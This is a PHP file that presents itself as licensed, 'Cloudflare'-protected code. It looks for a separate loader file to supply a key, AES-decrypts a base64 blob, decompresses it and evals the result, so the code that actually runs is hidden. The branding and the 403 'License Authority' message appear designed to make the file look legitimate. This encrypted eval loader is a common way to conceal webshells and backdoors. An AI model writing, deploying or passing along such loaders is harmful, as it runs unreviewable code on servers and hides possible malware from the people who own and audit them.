<?php
/* PROTECTED BY TALISMAN CLOUDFLARE EDGE ENCRYPTION v3.0 */
if(!function_exists('_talisman_runtime_key')){
  $lace92=__DIR__;
  while($lace92&&!file_exists($lace92.'/talisman_loader.php')){
    $p=dirname($lace92);if($p===$lace92)break;$lace92=$p;
  }
  if(file_exists($lace92.'/talisman_loader.php')){require_once $lace92.'/talisman_loader.php';}
}
$k483ac=function_exists('_talisman_runtime_key')?_talisman_runtime_key():false;
if($k483ac===false){header('HTTP/1.1 403 Forbidden');die('403 Security Error: Execution Locked by Cloudflare License Authority.');}
$p5435d=base64_decode('C2LOJL42HIErGT40OUfIKW5McTRoTUhQcFl0dDR3bWlNRU0yYkRBVG5JbzBpVGlPbExFeGg5TkhrOVR3WGxRUVdQRzJFMHBOWmtWZURyeDkxdk9kUkhneTNDclZWUDFVSjdBelRZL1ZtRWZ4UlVDYWtvZVZXaXBWYjVaU2FlUGpZNncxejhNYkIyRTJyVGwrdkVkRjFpSnI2eVBRMGMvc3BCUFhXSndnM3U1MTJUWEFvWWF2eDZtenJKaUFjNSsyL1VnQVFWT1B0WmFzVXdtenNPS3d6c2UvWkpyQm9QbjZzeWJ2SnBnMk4yN0lBbVdxakpsMWs5aHFtc1ZMNVYzTjQwUjBDMmFiaE9Ea2xQeFlGOSt0V1hpU0FINFFXUGF6NThCWUtaTHRLZ3BLOEtIQVdEemIyYXhPK0xLd2FpZUJrSmZtSzdFTFJqYm1xN2NY');
$i91491=openssl_cipher_iv_length('aes-256-cbc');
$v3dadc=substr($p5435d,0,$i91491);
$c05cfd=substr($p5435d,$i91491);
eval('?>'.gzinflate(openssl_decrypt($c05cfd,'aes-256-cbc',$k483ac,0,$v3dadc)));